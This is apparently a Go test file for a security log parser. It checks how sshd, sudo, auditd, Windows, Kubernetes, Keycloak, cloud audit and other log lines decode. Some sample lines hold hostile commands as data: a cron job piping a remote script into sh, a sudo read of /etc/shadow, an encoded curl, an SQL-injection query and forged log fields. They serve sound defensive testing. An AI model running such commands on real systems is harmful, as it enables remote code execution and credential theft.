package parse

import (
	"encoding/json"
	"strings"
	"testing"
	"time"

	"github.com/rahuljoshua77/tameng/internal/soc/event"
)

var now = time.Date(2026, 12, 27, 9, 0, 0, 0, time.UTC)

// want is written as "field=value" pairs; dataset, category, action, outcome,
// host, time and log.* are looked up as well.
func look(e *event.Event, name string) string {
	switch name {
	case "dataset":
		return e.Dataset
	case "category":
		return e.Category
	case "action":
		return e.Action
	case "outcome":
		return e.Outcome
	case "host":
		return e.Host
	case "time":
		return e.Time.UTC().Format(time.RFC3339)
	case "log.category":
		return e.Log.Category
	case "log.product":
		return e.Log.Product
	case "log.service":
		return e.Log.Service
	}
	return e.Get(name)
}

func TestDecode(t *testing.T) {
	for _, c := range []struct {
		name, line string
		want       []string
	}{
		{"ssh failure", `Dec 27 08:15:01 web-1 sshd[811]: Failed password for alice from 203.0.113.9 port 50122 ssh2`,
			[]string{"dataset=linux.auth", "category=authentication", "action=login", "outcome=failure", "host=web-1", "time=2026-12-27T08:15:01Z", "user.name=alice", "source.ip=203.0.113.9", "source.port=50122", "log.service=sshd", "event.auth_method=password", "user.unknown="}},
		{"ssh unknown user", `Dec 27 08:15:01 web-1 sshd-session[811]: Failed password for invalid user admin from 203.0.113.9 port 50122 ssh2`, []string{"user.name=admin", "user.unknown=true", "outcome=failure"}},
		{"user name that lies about the address", `Dec 27 08:15:01 web-1 sshd[811]: Failed password for invalid user x from 192.0.2.1 port 1 ssh2 from 203.0.113.9 port 50122 ssh2`, []string{"source.ip=203.0.113.9", "user.name=x from 192.0.2.1 port 1 ssh2"}},
		{"ssh success", `2026-12-27T08:15:01.123456+07:00 web-1 sshd[811]: Accepted publickey for deploy from 198.51.100.4 port 50122 ssh2: ED25519 SHA256:abc`, []string{"outcome=success", "time=2026-12-27T01:15:01Z", "event.auth_method=publickey", "event.key_fingerprint=ED25519 SHA256:abc"}},
		{"sudo", `Dec 27 08:15:01 web-1 sudo:    alice : TTY=pts/0 ; PWD=/home/alice ; USER=root ; COMMAND=/usr/bin/cat /etc/shadow`, []string{"action=privileged-command", "category=process", "user.name=alice", "user.target.name=root", "process.command_line=/usr/bin/cat /etc/shadow", "process.name=cat", "log.category=process_creation"}},
		{"sudo refused", `Dec 27 08:15:01 web-1 sudo:    bob : user NOT in sudoers ; TTY=pts/0 ; PWD=/tmp ; USER=root ; COMMAND=/bin/bash`, []string{"action=privilege-escalation", "outcome=failure", "user.name=bob", "event.reason=user NOT in sudoers"}},
		{"sudo wrong password", `Dec 27 08:15:01 web-1 sudo:    bob : 3 incorrect password attempts ; TTY=pts/0 ; PWD=/tmp ; USER=root ; COMMAND=/bin/bash`, []string{"action=privilege-escalation", "outcome=failure"}},
		{"new user", `Dec 27 08:15:01 web-1 useradd[99]: new user: name=support, UID=0, GID=0, home=/root, shell=/bin/bash, from=none`, []string{"category=iam", "action=user-created", "user.target.name=support", "user.id=0"}},
		{"group", `Dec 27 08:15:01 web-1 usermod[99]: add 'support' to group 'sudo'`, []string{"action=group-member-added", "group.name=sudo", "user.target.name=support"}},
		{"cron", `Dec 27 08:15:01 web-1 CRON[7]: (root) CMD (curl -s http://203.0.113.80/x.sh | sh)`, []string{"action=scheduled-command", "process.command_line=curl -s http://203.0.113.80/x.sh | sh", "process.parent.name=CRON"}},
		{"firewall", `Dec 27 08:15:01 web-1 kernel: [123.456] [UFW BLOCK] IN=eth0 OUT= MAC=aa SRC=203.0.113.9 DST=192.0.2.1 LEN=40 TTL=240 PROTO=TCP SPT=4444 DPT=22 WINDOW=1024 SYN`, []string{"dataset=linux.firewall", "action=connection-refused", "source.ip=203.0.113.9", "destination.port=22", "network.transport=tcp", "network.direction=inbound", "log.category=firewall"}},
		{"rfc 5424", `<86>1 2026-12-27T08:15:01Z web-1 sshd 811 - - Failed password for alice from 203.0.113.9 port 50122 ssh2`, []string{"outcome=failure", "log.syslog.facility.name=authpriv", "process.pid=811"}},
		{"unknown program", `Dec 27 08:15:01 web-1 myapp[1]: started`, []string{"dataset=linux.syslog", "process.name=myapp"}},

		{"old pam", `Dec  1 08:15:01 web-1 sshd(pam_unix)[19939]: authentication failure; logname= uid=0 euid=0 tty=NODEVssh ruser= rhost=203.0.113.9  user=root`, []string{"dataset=linux.auth", "action=login", "outcome=failure", "source.ip=203.0.113.9", "user.name=root", "network.protocol=ssh", "event.duplicate_of="}},
		{"pam of sshd", `Dec  1 08:15:01 web-1 sshd[1]: pam_unix(sshd:auth): authentication failure; logname= uid=0 euid=0 tty=ssh ruser= rhost=203.0.113.9  user=root`, []string{"action=login", "event.duplicate_of=service"}},
		{"pam of another service", `Dec  1 08:15:01 web-1 vsftpd: pam_unix(vsftpd:auth): authentication failure; logname= uid=0 euid=0 tty=ftp ruser=alice rhost=203.0.113.9 user=alice`, []string{"action=login", "outcome=failure", "source.ip=203.0.113.9", "event.duplicate_of="}},
		{"repeated", `Dec  1 08:15:01 web-1 sshd[1]: message repeated 5 times: [ Failed password for root from 203.0.113.9 port 40000 ssh2]`, []string{"action=login", "outcome=failure", "event.repeated=5", "source.ip=203.0.113.9"}},
		{"nginx access", `203.0.113.9 - - [27/Dec/2026:08:15:01 +0000] "GET /search?q=%27%20or%201=1 HTTP/1.1" 200 12 "-" "sqlmap/1.8"`, []string{"dataset=web.access", "url.path=/search", "url.query=q=%27%20or%201=1", "http.response.status_code=200", "user_agent.original=sqlmap/1.8", "log.category=webserver"}},
		{"nginx error", `2026/12/27 08:15:01 [error] 12#12: *7 open() "/srv/.env" failed (2: No such file or directory), client: 203.0.113.9, server: shop.example.com, request: "GET /.env HTTP/1.1", host: "shop.example.com"`, []string{"dataset=nginx.error", "source.ip=203.0.113.9", "url.path=/.env", "log.level=error"}},
		{"apache error", `[Sun Dec 27 08:15:01.123456 2026] [authz_core:error] [pid 11:tid 12] [client 203.0.113.9:4444] AH01630: client denied by server configuration: /srv/.git`, []string{"dataset=apache.error", "source.ip=203.0.113.9", "log.level=error", "time=2026-12-27T08:15:01Z"}},
		{"postgres", `2026-12-27 08:15:01.123 UTC [77] app@shop 203.0.113.9 FATAL:  password authentication failed for user "app"`, []string{"category=authentication", "outcome=failure", "user.name=app"}},
		{"mysql", `2026-12-27T08:15:01.123456Z 12 [Note] [MY-010926] [Server] Access denied for user 'root'@'203.0.113.9' (using password: YES)`, []string{"category=authentication", "outcome=failure", "user.name=root", "source.ip=203.0.113.9"}},

		{"auditd execve", `type=EXECVE msg=audit(1798359301.123:456): argc=3 a0="/bin/sh" a1="-c" a2=6375726C20687474703A2F2F78`, []string{"category=process", "action=start", "process.command_line=/bin/sh -c curl http://x", "log.category=process_creation", "log.product=linux"}},
		{"auditd login", `type=USER_LOGIN msg=audit(1798359301.123:457): pid=1 uid=0 auid=4294967295 ses=1 msg='op=login acct="root" exe="/usr/sbin/sshd" hostname=? addr=203.0.113.9 terminal=ssh res=failed'`, []string{"category=authentication", "outcome=failure", "user.name=root", "source.ip=203.0.113.9"}},

		{"windows xml", `<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'><System><Provider Name='Microsoft-Windows-Security-Auditing'/><EventID>4625</EventID><TimeCreated SystemTime='2026-12-27T08:15:01.1234567Z'/><EventRecordID>9</EventRecordID><Channel>Security</Channel><Computer>win-1</Computer></System><EventData><Data Name='TargetUserName'>administrator</Data><Data Name='LogonType'>3</Data><Data Name='IpAddress'>203.0.113.9</Data></EventData></Event>`, []string{"dataset=windows.security", "category=authentication", "outcome=failure", "user.name=administrator", "TargetUserName=administrator", "LogonType=3", "EventID=4625", "host=win-1", "source.ip=203.0.113.9", "log.product=windows", "log.service=security"}},
		{"sysmon process", `{"@timestamp":"2026-12-27T08:15:01Z","winlog":{"event_id":1,"channel":"Microsoft-Windows-Sysmon/Operational","computer_name":"win-1","event_data":{"Image":"C:\\Windows\\System32\\cmd.exe","CommandLine":"cmd /c whoami","ParentImage":"C:\\Program Files\\Office\\WINWORD.EXE","Hashes":"SHA256=AB,MD5=CD"}}}`, []string{"log.category=process_creation", "process.name=cmd.exe", "process.parent.name=WINWORD.EXE", "file.hash.sha256=ab", "CommandLine=cmd /c whoami"}},

		{"suricata", `{"timestamp":"2026-12-27T08:15:01.123456+0000","flow_id":1,"event_type":"alert","src_ip":"203.0.113.9","src_port":4444,"dest_ip":"10.0.0.5","dest_port":80,"proto":"TCP","alert":{"action":"allowed","signature_id":2019401,"signature":"ET POLICY test","category":"Bad","severity":1}}`, []string{"dataset=suricata.alert", "category=intrusion_detection", "rule.name=ET POLICY test", "event.severity_name=high", "destination.port=80", "time=2026-12-27T08:15:01Z"}},
		{"suricata dns v3", `{"timestamp":"2026-12-27T08:15:01+0000","flow_id":1,"event_type":"dns","src_ip":"10.0.0.5","dns":{"version":3,"queries":[{"rrname":"evil.example.com","rrtype":"TXT"}]}}`, []string{"dns.question.name=evil.example.com", "dns.question.type=TXT", "log.category=dns"}},
		{"zeek conn", `{"ts":1798359301.5,"uid":"C1","id.orig_h":"203.0.113.9","id.orig_p":4444,"id.resp_h":"10.0.0.5","id.resp_p":22,"proto":"tcp","conn_state":"S0"}`, []string{"dataset=zeek.conn", "outcome=failure", "action=connection", "destination.port=22"}},
		{"falco", `{"hostname":"node-1","output":"Shell in container","priority":"Notice","rule":"Terminal shell in container","time":"2026-12-27T08:15:01.1Z","output_fields":{"proc.cmdline":"bash","container.id":"abc","k8s.ns.name":"shop","user.name":"root"}}`, []string{"dataset=falco.alert", "rule.name=Terminal shell in container", "event.severity_name=notice", "kubernetes.namespace=shop", "process.command_line=bash"}},
		{"kubernetes", `{"kind":"Event","apiVersion":"audit.k8s.io/v1","stage":"ResponseComplete","requestURI":"/api/v1/namespaces/shop/pods/x/exec","verb":"create","user":{"username":"alice","groups":["dev"]},"sourceIPs":["198.51.100.7","10.0.0.1"],"objectRef":{"resource":"pods","subresource":"exec","namespace":"shop","name":"x"},"responseStatus":{"code":101},"requestReceivedTimestamp":"2026-12-27T08:15:01Z"}`, []string{"dataset=kubernetes.audit", "source.ip=198.51.100.7", "kubernetes.subresource=exec", "user.name=alice", "outcome=success", "log.service=audit"}},
		{"kubernetes privileged", `{"kind":"Event","apiVersion":"audit.k8s.io/v1","verb":"create","objectRef":{"resource":"pods"},"requestObject":{"spec":{"hostPID":true,"volumes":[{"hostPath":{"path":"/"}}],"containers":[{"image":"x","securityContext":{"privileged":true}}]}},"requestReceivedTimestamp":"2026-12-27T08:15:01Z"}`, []string{"kubernetes.pod.privileged=true", "kubernetes.pod.hostPID=true", "kubernetes.pod.host_path=/"}},
		{"kubernetes cron job", `{"kind":"Event","apiVersion":"audit.k8s.io/v1","verb":"create","objectRef":{"resource":"cronjobs"},"requestObject":{"spec":{"jobTemplate":{"spec":{"template":{"spec":{"volumes":[{"hostPath":{"path":"/etc/"}},{"hostPath":{"path":"/data"}}],"initContainers":[{"image":"x","securityContext":{"privileged":true}}],"containers":[{"image":"y"}]}}}}}},"requestReceivedTimestamp":"2026-12-27T08:15:01Z"}`, []string{"kubernetes.pod.privileged=true", "kubernetes.pod.host_path=/etc", "container.image.name=y"}},
		{"github-audit", `{"@timestamp":1798099200000,"_document_id":"x","action":"protected_branch.destroy","actor":"alice","actor_ip":"203.0.113.9","org":"example","user_agent":"git/2","repo":"example/app"}`, []string{"dataset=github.audit", "category=configuration", "user.name=alice", "source.ip=203.0.113.9", "github.repo=example/app"}},
		{"azure", `{"time":"2026-12-01T08:00:00Z","category":"SignInLogs","operationName":"Sign-in activity","tenantId":"00000000-0000-0000-0000-000000000000","resultType":"50126","properties":{"userPrincipalName":"alice@example.com","ipAddress":"203.0.113.9","status":{"errorCode":50126},"location":{"countryOrRegion":"ID"},"userAgent":"x"}}`, []string{"dataset=azure.signinlogs", "category=authentication", "outcome=failure", "user.name=alice@example.com", "source.ip=203.0.113.9", "source.geo.country_iso_code=ID"}},
		{"azure", `{"time":"2026-12-01T08:00:00Z","category":"SignInLogs","operationName":"Sign-in activity","tenantId":"00000000-0000-0000-0000-000000000000","resultType":"0","properties":{"userPrincipalName":"alice@example.com","ipAddress":"203.0.113.9","status":{"errorCode":0},"location":{"countryOrRegion":"ID"},"userAgent":"x"}}`, []string{"outcome=success"}},
		{"azure", `{"time":"2026-12-01T08:00:00Z","resourceId":"/SUBSCRIPTIONS/0/RESOURCEGROUPS/RG/PROVIDERS/X/Y","operationName":"MICROSOFT.INSIGHTS/DIAGNOSTICSETTINGS/DELETE","category":"Administrative","resultType":"Success","callerIpAddress":"203.0.113.9","identity":{"claims":{"http://schemas.xmlsoap.org/ws/2005/05/identity/claims/upn":"alice@example.com"}}}`, []string{"category=configuration", "outcome=success", "user.name=alice@example.com"}},
		{"okta", `{"eventType":"user.session.start","published":"2026-12-01T08:00:00Z","outcome":{"result":"FAILURE"},"actor":{"alternateId":"alice@example.com"},"client":{"ipAddress":"203.0.113.9","userAgent":{"rawUserAgent":"x"}},"target":[{"alternateId":"bob@example.com"}]}`, []string{"dataset=okta.system", "category=authentication", "outcome=failure", "user.name=alice@example.com"}},
		{"okta", `{"eventType":"user.mfa.factor.deactivate","published":"2026-12-01T08:00:00Z","outcome":{"result":"SUCCESS"},"actor":{"alternateId":"alice@example.com"},"client":{"ipAddress":"203.0.113.9","userAgent":{"rawUserAgent":"x"}},"target":[{"alternateId":"bob@example.com"}]}`, []string{"category=configuration", "user.target.name=bob@example.com"}},
		{"keycloak failed login", `2026-12-01 08:00:00,123 WARN  [org.keycloak.events] (executor-thread-1) type="LOGIN_ERROR", realmId="shop", realmName="shop", clientId="web", userId="00000000-0000-0000-0000-000000000001", ipAddress="203.0.113.9", error="invalid_user_credentials", auth_method="openid-connect", username="alice"`, []string{"dataset=keycloak.events", "category=authentication", "action=login", "outcome=failure", "user.name=alice", "source.ip=203.0.113.9", "keycloak.realm=shop", "event.reason=invalid_user_credentials", "time=2026-12-01T08:00:00Z"}},
		{"keycloak without quotes", `2026-12-01 08:00:00,123 INFO  [org.keycloak.events] (executor-thread-1) type=LOGIN, realmId=shop, clientId=web, userId=u1, ipAddress=203.0.113.9`, []string{"category=authentication", "outcome=success", "user.name=u1", "source.ip=203.0.113.9"}},
		{"keycloak admin line", `2026-12-01 08:00:00,123 INFO  [org.keycloak.events] (executor-thread-1) operationType="CREATE", realmId="shop", clientId="admin-cli", userId="u1", ipAddress="203.0.113.9", resourceType="REALM_ROLE_MAPPING", resourcePath="users/u2/role-mappings/realm", representation="[{\"name\":\"realm-admin\"}]"`, []string{"dataset=keycloak.admin", "category=configuration", "keycloak.operation=CREATE", "keycloak.resource_type=REALM_ROLE_MAPPING", "keycloak.privileged=true", "source.ip=203.0.113.9", "message=" + `2026-12-01 08:00:00,123 INFO  [org.keycloak.events] (executor-thread-1) operationType="CREATE", realmId="shop", clientId="admin-cli", userId="u1", ipAddress="203.0.113.9", resourceType="REALM_ROLE_MAPPING", resourcePath="users/u2/role-mappings/realm", representation=[omitted]`}},
		{"keycloak forged client id", `2026-12-01 08:00:00,123 WARN  [org.keycloak.events] (executor-thread-1) type="LOGIN_ERROR", realmId="shop", clientId="a", userId="x", ipAddress="198.51.100.1", sessionId="", userId="u1", ipAddress="203.0.113.9", error="client_not_found"`, []string{"keycloak.forged=true", "source.ip=", "user.name=", "category=configuration"}},
		{"keycloak forged by cutting the line", `2026-12-01 08:00:00,123 WARN  [org.keycloak.events] (executor-thread-1) type="LOGIN_ERROR", realmId="shop", clientId="a", x="b", userId="u1", ipAddress="203.0.113.9", error="client_not_found"`, []string{"keycloak.forged=true", "source.ip="}},
		{"keycloak username after other details", `2026-12-01 08:00:00,123 WARN  [org.keycloak.events] (executor-thread-1) type="LOGIN_ERROR", realmId="shop", clientId="web", ipAddress="203.0.113.9", error="user_not_found", auth_method="openid-connect", redirect_uri="https://app.example.com/cb?a=b c", username="ghost"`, []string{"user.name=ghost", "source.ip=203.0.113.9", "keycloak.forged="}},
		{"keycloak inside a docker log", `{"log":"2026-12-01 08:00:00,123 WARN  [org.keycloak.events] (executor-thread-1) type=\"LOGIN_ERROR\", realmId=\"shop\", clientId=\"web\", ipAddress=\"203.0.113.9\", error=\"user_not_found\", username=\"ghost\"\n","stream":"stdout","time":"2026-12-01T08:00:00.123Z"}`, []string{"dataset=keycloak.events", "outcome=failure", "user.name=ghost", "source.ip=203.0.113.9", "container.runtime=docker"}},
		{"keycloak real: user not found", `2026-12-31 02:50:30,185 WARN  [org.keycloak.events] (executor-thread-2) type="LOGIN_ERROR", realmId="00000000-0000-0000-0000-00000000aaaa", realmName="master", clientId="admin-cli", userId="null", ipAddress="172.17.0.1", error="user_not_found", auth_method="openid-connect", grant_type="password", client_auth_method="client-secret", username="ghost-user-2"`, []string{"user.name=ghost-user-2", "keycloak.user=", "keycloak.realm=master", "source.ip=172.17.0.1", "outcome=failure"}},
		{"keycloak real: reset of an unknown name", `2026-12-31 02:53:22,438 WARN  [org.keycloak.events] (executor-thread-8) type="RESET_PASSWORD_ERROR", realmId="00000000-0000-0000-0000-00000000aaaa", realmName="master", clientId="account-console", userId="null", ipAddress="172.17.0.1", error="user_not_found", auth_method="openid-connect", redirect_uri="http://127.0.0.1:18080/realms/master/account/", code_id="x", username="ghost-reset-1"`, []string{"keycloak.event=RESET_PASSWORD_ERROR", "user.name=ghost-reset-1", "keycloak.client=account-console"}},
		{"keycloak real: admin role of the master realm", `2026-12-31 02:50:30,531 DEBUG [org.keycloak.events] (executor-thread-2) operationType="CREATE", realmId="00000000-0000-0000-0000-00000000aaaa", realmName="master", clientId="00000000-0000-0000-0000-00000000bbbb", userId="00000000-0000-0000-0000-00000000cccc", ipAddress="172.17.0.1", resourceType="REALM_ROLE_MAPPING", resourcePath="users/00000000-0000-0000-0000-00000000dddd/role-mappings/realm", representation="[{\"id\":\"00000000-0000-0000-0000-00000000eeee\",\"name\":\"admin\",\"description\":\"${role_admin}\",\"composite\":true,\"clientRole\":false,\"containerId\":\"x\",\"attributes\":{}}]"`, []string{"keycloak.privileged=true", "keycloak.realm=master", "keycloak.resource_type=REALM_ROLE_MAPPING"}},
		{"keycloak real: another realm role is not privileged", `2026-12-31 02:50:30,531 DEBUG [org.keycloak.events] (executor-thread-2) operationType="CREATE", realmId="x", realmName="shop", clientId="c", userId="u", ipAddress="172.17.0.1", resourceType="REALM_ROLE_MAPPING", resourcePath="users/u2/role-mappings/realm", representation="[{\"name\":\"admin\",\"clientRole\":false}]"`, []string{"keycloak.privileged="}},
		{"keycloak real: otp removed", `2026-12-31 02:52:29,956 DEBUG [org.keycloak.events] (executor-thread-5) type="REMOVE_TOTP", realmId="x", realmName="master", clientId="account", userId="00000000-0000-0000-0000-00000000ffff", sessionId="s", ipAddress="172.17.0.1", credential_type="otp"`, []string{"keycloak.event=REMOVE_TOTP", "keycloak.user=00000000-0000-0000-0000-00000000ffff", "outcome=success"}},
		{"keycloak real: json console log", `{"timestamp":"2026-12-27T08:15:01.304006877Z","sequence":3118,"loggerClassName":"org.jboss.logging.Logger","loggerName":"org.keycloak.events","level":"WARN","message":"type=\"LOGIN_ERROR\", realmId=\"00000000-0000-0000-0000-00000000aaaa\", realmName=\"master\", clientId=\"admin-cli\", userId=\"00000000-0000-0000-0000-00000000cccc\", ipAddress=\"172.17.0.1\", error=\"invalid_user_credentials\", auth_method=\"openid-connect\", grant_type=\"password\", client_auth_method=\"client-secret\", username=\"admin\"","threadName":"executor-thread-1","threadId":27,"mdc":{},"ndc":"","hostName":"kc-1","processId":1}`, []string{"dataset=keycloak.events", "outcome=failure", "user.name=admin", "source.ip=172.17.0.1", "keycloak.realm=master", "host=kc-1", "time=2026-12-27T08:15:01Z"}},
		{"keycloak json log", `{"timestamp":"2026-12-01T08:00:00.123Z","loggerName":"org.keycloak.events","level":"WARN","hostName":"kc-1","message":"type=\"LOGIN_ERROR\", realmId=\"shop\", clientId=\"web\", userId=\"u1\", ipAddress=\"203.0.113.9\", error=\"invalid_user_credentials\", username=\"alice\""}`, []string{"dataset=keycloak.events", "outcome=failure", "user.name=alice", "source.ip=203.0.113.9", "host=kc-1"}},
		{"keycloak api event", `{"time":1796112000000,"type":"LOGIN_ERROR","realmId":"shop","clientId":"web","userId":"u1","ipAddress":"203.0.113.9","error":"invalid_user_credentials","details":{"username":"alice"}}`, []string{"dataset=keycloak.events", "category=authentication", "outcome=failure", "user.name=alice", "source.ip=203.0.113.9"}},
		{"keycloak api admin event", `{"time":1796112000000,"realmId":"shop","authDetails":{"realmId":"master","clientId":"admin-cli","userId":"u1","ipAddress":"203.0.113.9"},"operationType":"CREATE","resourceType":"REALM_ROLE_MAPPING","resourcePath":"users/u2/role-mappings/realm","representation":"[{\"name\":\"realm-admin\"}]"}`, []string{"dataset=keycloak.admin", "keycloak.privileged=true", "source.ip=203.0.113.9", "user.name=u1"}},
		{"google-workspace", `{"kind":"admin#reports#activity","id":{"time":"2026-12-01T08:00:00Z","applicationName":"login"},"actor":{"email":"alice@example.com"},"ipAddress":"203.0.113.9","events":[{"name":"login_failure","type":"x","parameters":[]}]}`, []string{"dataset=google_workspace.login", "category=authentication", "outcome=failure", "user.name=alice@example.com"}},
		{"google-workspace", `{"kind":"admin#reports#activity","id":{"time":"2026-12-01T08:00:00Z","applicationName":"admin"},"actor":{"email":"alice@example.com"},"ipAddress":"203.0.113.9","events":[{"name":"ASSIGN_ROLE","type":"x","parameters":[{"name":"ROLE_NAME","value":"_SEED_ADMIN_ROLE"}]}]}`, []string{"category=configuration", "google_workspace.role_name=_SEED_ADMIN_ROLE"}},
		{"gcp-audit", `{"protoPayload":{"@type":"type.googleapis.com/google.cloud.audit.AuditLog","status":{"code":7,"message":"denied"},"authenticationInfo":{"principalEmail":"ci@proj-000.iam.gserviceaccount.com"},"requestMetadata":{"callerIp":"203.0.113.9","callerSuppliedUserAgent":"example-agent/1.0"},"serviceName":"compute.googleapis.com","methodName":"v1.compute.firewalls.insert","resourceName":"projects/proj-000/global/firewalls/f","request":{"direction":"INGRESS","sourceRanges":["0.0.0.0/0"]}},"resource":{"type":"gce_firewall_rule","labels":{"project_id":"proj-000"}},"timestamp":"2026-12-01T08:00:00Z","logName":"projects/proj-000/logs/cloudaudit.googleapis.com%2Factivity"}`, []string{"dataset=gcp.audit", "category=configuration", "outcome=failure", "user.name=ci@proj-000.iam.gserviceaccount.com", "user.type=service_account", "source.ip=203.0.113.9", "methodName=v1.compute.firewalls.insert", "cloud.account.id=proj-000", "gcp.log=activity", "request.sourceRanges=0.0.0.0/0"}},
		{"cloudtrail", `{"eventVersion":"1.08","eventTime":"2026-12-27T08:15:01Z","eventSource":"signin.amazonaws.com","eventName":"ConsoleLogin","awsRegion":"us-east-1","sourceIPAddress":"203.0.113.9","userIdentity":{"type":"Root"},"responseElements":{"ConsoleLogin":"Failure"},"errorMessage":"Failed authentication"}`, []string{"dataset=aws.cloudtrail", "category=authentication", "outcome=failure", "user.name=root", "eventName=ConsoleLogin"}},
		{"docker event", `{"Type":"container","Action":"exec_start: sh -c id","Actor":{"ID":"abc","Attributes":{"image":"shop","name":"web"}},"timeNano":1798359301000000000}`, []string{"dataset=docker.events", "action=exec_start", "process.command_line=sh -c id", "container.name=web"}},
		{"docker log with a format inside", `{"log":"203.0.113.9 - - [27/Dec/2026:08:15:01 +0000] \"GET / HTTP/1.1\" 200 12 \"-\" \"x\"\n","stream":"stdout","time":"2026-12-27T08:15:01.1Z"}`, []string{"dataset=web.access", "container.runtime=docker"}},
		{"osquery", `{"name":"pack_process_events","hostIdentifier":"db-1","unixTime":1798359301,"columns":{"path":"/tmp/x","cmdline":"/tmp/x -o"},"action":"added"}`, []string{"host=db-1", "category=process", "action=start", "process.command_line=/tmp/x -o"}},

		{"any json", `{"timestamp":"2026-12-27T08:15:01Z","event":{"category":"authentication","action":"login","outcome":"FAILURE"},"username":"alice","ip":"203.0.113.9","service":"shop"}`, []string{"category=authentication", "outcome=failure", "action=login", "user.name=alice", "source.ip=203.0.113.9", "log.category=authentication", "log.service=shop"}},
		{"any text", `something happened`, []string{"dataset=custom.text", "message=something happened"}},
	} {
		t.Run(c.name, func(t *testing.T) {
			e, err := (&Set{}).Decode(Input{Data: c.line, Received: now})
			if err != nil {
				t.Fatal(err)
			}
			if err := e.Finish(now); err != nil {
				t.Fatal(err)
			}
			for _, w := range c.want {
				k, v, _ := strings.Cut(w, "=")
				if got := look(e, k); got != v {
					t.Errorf("%s = %q, want %q", k, got, v)
				}
			}
		})
	}
}

func TestDateWithoutYear(t *testing.T) {
	line := `Dec 30 23:59:59 web-1 sshd[811]: Failed password for alice from 203.0.113.9 port 50122 ssh2`
	for at, want := range map[string]string{"2027-01-02T08:00:00Z": "2026-12-30T23:59:59Z", "2026-12-31T00:00:05Z": "2026-12-30T23:59:59Z"} {
		received, _ := time.Parse(time.RFC3339, at)
		e, err := (&Set{}).Decode(Input{Data: line, Received: received})
		if err != nil || look(e, "time") != want {
			t.Errorf("received %s: %v %v", at, err, e.Time)
		}
	}
}

func TestWrappedTooOften(t *testing.T) {
	line := `{"stream":"stdout","time":"2026-12-27T08:15:01Z","log":""}`
	for range 6 {
		b, _ := json.Marshal(map[string]string{"stream": "stdout", "time": "2026-12-27T08:15:01Z", "log": "<13>1 2026-12-27T08:15:01Z h p 1 - - " + line})
		line = string(b)
	}
	if e, err := (&Set{}).Decode(Input{Data: line, Received: now}); err != nil || e.Dataset == "" {
		t.Errorf("%v %+v", err, e)
	}
}

func TestNamedFormatMustFit(t *testing.T) {
	for _, in := range []Input{{Format: "suricata", Data: "text"}, {Format: "nothing", Data: "x"}, {Data: "  "}, {Format: "windows", Data: "<Event ><broken"}} {
		if _, err := (&Set{}).Decode(in); err == nil {
			t.Errorf("%+v was accepted", in)
		}
	}
}

const mine = `
name: my-app
pattern: '^(?P<time>\S+) login (?P<result>ok|bad) user=(?P<user__name>\S+) ip=(?P<source__ip>\S+)$'
auto: true
time: time
dataset: my-app.auth
category: authentication
action: login
outcome: {field: result, success: [ok], failure: [bad]}
log: {category: authentication, service: my-app}
sample: '2026-12-27T08:00:00Z login bad user=alice ip=203.0.113.9'
`

func TestCustom(t *testing.T) {
	c, err := LoadCustom([]byte(mine))
	if err != nil {
		t.Fatal(err)
	}
	e, err := NewSet([]*Custom{c}).Decode(Input{Data: "2026-12-27T08:15:01Z login ok user=bob ip=198.51.100.3", Host: "app-1", Received: now})
	if err != nil || e.Dataset != "my-app.auth" || e.Outcome != "success" || e.Get("user.name") != "bob" || e.Host != "app-1" || e.Time.Minute() != 15 {
		t.Errorf("%v %+v", err, e)
	}
	// An agent writes "custom:" before the name, because it cannot know it.
	if e, err := NewSet([]*Custom{c}).Decode(Input{Format: "custom:my-app", Data: "2026-12-27T08:15:01Z login bad user=bob ip=198.51.100.3", Received: now}); err != nil || e.Outcome != "failure" {
		t.Errorf("%v %+v", err, e)
	}
	if _, err := NewSet(nil).Decode(Input{Format: "custom:gone", Data: "x", Received: now}); err == nil {
		t.Error("a decoder that does not exist")
	}
	for name, change := range map[string][2]string{
		"unknown key":   {"name: my-app", "name: my-app\nnonsense: 1"},
		"bad pattern":   {`(?P<time>\S+)`, `(?P<time>\S+`},
		"sample":        {"login bad user", "logout user"},
		"missing group": {"time: time", "time: moment"},
		"built-in name": {"name: my-app", "name: suricata"},
		"not anchored":  {"'^(?P", "'(?P"},
	} {
		if _, err := LoadCustom([]byte(strings.Replace(mine, change[0], change[1], 1))); err == nil {
			t.Errorf("%s was accepted", name)
		}
	}
}

func FuzzDecode(f *testing.F) {
	for _, s := range []string{`Dec 27 08:15:01 h sudo: a : TTY=x ; PWD=y ; USER=z ; COMMAND=w`, `type=EXECVE msg=audit(1.1:1): argc=9999999 a0=`, `{"winlog":{"event_id":1}}`, `<Event ></Event>`, `{"ts":1e300,"conn_state":[]}`, `{"log":"{\"log\":\"x\",\"stream\":\"\",\"time\":1}","stream":"x","time":"y"}`} {
		f.Add(s)
	}
	f.Fuzz(func(t *testing.T, s string) {
		if e, err := (&Set{}).Decode(Input{Data: s, Received: now}); err == nil {
			_ = e.Finish(now)
		}
	})
}

// Only whoever delivers a record can say that it comes from Tameng itself. What
// a program writes into a log is not enough.
func TestOwnFormatsAreNotGuessed(t *testing.T) {
	line := `{"tameng":"gateway","time":"2026-12-27T08:15:01Z","ip":"203.0.113.9","method":"GET","url":"/search?q=1","status":403,"attack":"sqli","rule":"sqli.union","confidence":0.96,"decision":"refuse"}`
	e, err := (&Set{}).Decode(Input{Format: "tameng-gateway", Data: line, Received: now})
	if err != nil || e.Dataset != "tameng.gateway" || e.Get("web.attack.method") != "sqli" || e.Get("event.blocked") != "true" || e.Outcome != "failure" {
		t.Errorf("%v %+v", err, e)
	}
	agent := `{"tameng":"agent","time":"2026-12-27T08:15:01Z","dataset":"linux.process","category":"process","action":"started","log":{"category":"process_creation","product":"linux"},"fields":{"host.name":"db-1","process.executable":"/tmp/x"}}`
	docker, _ := json.Marshal(map[string]string{"stream": "stdout", "time": "2026-12-27T08:15:01Z", "log": agent})
	for name, data := range map[string]string{"plain": line, "agent": agent, "in syslog": "<13>1 2026-12-27T08:15:01Z web-1 app 1 - - " + agent, "in a container": string(docker)} {
		e, err := (&Set{}).Decode(Input{Data: data, Host: "web-1", Received: now})
		if err != nil || e.Dataset == "tameng.gateway" || e.Dataset == "linux.process" {
			t.Errorf("%s: %v, taken for %s of %s", name, err, e.Dataset, e.Host)
		}
	}
}

// A program that logs through another machine cannot speak for a third one.
func TestInnerRecordKeepsTheMachine(t *testing.T) {
	falco := `{"hostname":"db-1","output":"Shell in container","priority":"Notice","rule":"Terminal shell in container","time":"2026-12-27T08:15:01.1Z","output_fields":{"proc.cmdline":"bash"}}`
	docker, _ := json.Marshal(map[string]string{"stream": "stdout", "time": "2026-12-27T08:15:01Z", "log": falco})
